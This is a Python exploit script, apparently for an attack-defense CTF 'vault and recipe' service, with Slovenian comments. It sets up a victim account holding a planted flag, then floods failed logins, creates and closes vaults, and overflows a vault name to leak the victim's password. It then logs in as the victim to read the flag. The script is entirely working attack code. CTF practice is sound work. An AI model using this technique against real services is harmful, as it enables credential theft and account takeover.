#!/usr/bin/env python3
import os
import sys
import json
from pwn import log
from client import Client, get_random_length_string, MAX_USERNAME_LEN, MAX_PASSWORD_LEN, MAX_VAULT_NAME_LEN

def setup_victim(ip):
    print("creating victim acc")
    victim_username = "yourmom"
    victim_password = "victimpass"

    client = Client(ip, port)
    client.connect()

    client.signup(victim_username, victim_password)
    print(f"created victim acc: {victim_username}/{victim_password}")
    client.login(victim_username, victim_password)
    print("logged in")

    vault_name = "victim_vault"
    client.create_vault(vault_name)
    client.back()
    open_vaults = client.list_open_vaults()
    vault_id = open_vaults[0]["id"]
    print(f"vault created: {vault_name}, ID: {vault_id}")

    #simuliram flag
    client.enter_vault(vault_id)
    recipe_name = "flag_recipe"
    recipe_author = "chef"
    recipe_description = "CTF{YIPEE_LAH_GREM_SPAT}"
    client.create_recipe(recipe_name, recipe_author, recipe_description)
    open_recipes = client.list_open_recipes()
    recipe_id = open_recipes[0]["id"]
    print(f"victim recipe: {recipe_name}, ID: {recipe_id}")

    client.logout()
    print("setup narjen\n")

    return {
        "username": victim_username,
        "vault": vault_id,
        "recipe": recipe_id
    }

def exploit(ip, FLAG_ID):
    print("starting exploit")
    STARTING_FD = 4

    attacker_username = get_random_length_string(MAX_USERNAME_LEN)
    attacker_password = get_random_length_string(MAX_PASSWORD_LEN)

    attacker_client = Client(ip, port)
    attacker_client.connect()
    print(f"connected as attacker: {attacker_username}/{attacker_password}")

    attacker_client.signup(attacker_username, attacker_password)
    print("attacker acc created")

    #floodas login attempte
    for i in range(STARTING_FD, 0x101):
        try:
            attacker_client.login(FLAG_ID["username"], "", should_fail=True)
        except Exception as e:
            print(f"failed {i} : {e}")

    attacker_client.login(attacker_username, attacker_password)
    print("attacker login successful")

    #nardis 2 vaulta
    attacker_client.create_vault("test_vault_1")
    attacker_client.back()
    attacker_client.create_vault("test_vault_2")
    attacker_client.back()
    print("created vaults")

    #zapres prvega
    open_vaults = attacker_client.list_open_vaults()
    attacker_client.close_vault(open_vaults[0]["id"])
    print("closed first vault")

    #overflow
    attacker_client.create_vault("A"*MAX_VAULT_NAME_LEN)
    attacker_client.back()
    print("overflowed vault created")

    #odpres drugi vault in leakas password
    attacker_client.enter_vault(open_vaults[1]["id"])
    recipes = attacker_client.list_recipes()
    leaked_password = recipes[0]["name"]
    print(f"leaked passwd: {leaked_password}")

    attacker_client.back()
    attacker_client.logout()

    #z leaked pass dobis flag
    checker_client = Client(ip, port)
    checker_client.connect()
    checker_client.login(FLAG_ID["username"], leaked_password)
    checker_client.open_vault(FLAG_ID["vault"])
    checker_client.open_recipe(FLAG_ID["recipe"])
    flag = checker_client.show_recipe()["description"]
    #print(flag)

    return flag

if __name__ == "__main__":
    ip = sys.argv[1]
    port = sys.argv[2]
    FLAG_ID = setup_victim(ip)
    flag = exploit(ip, FLAG_ID)
    log.success(f"Flag: {flag}")
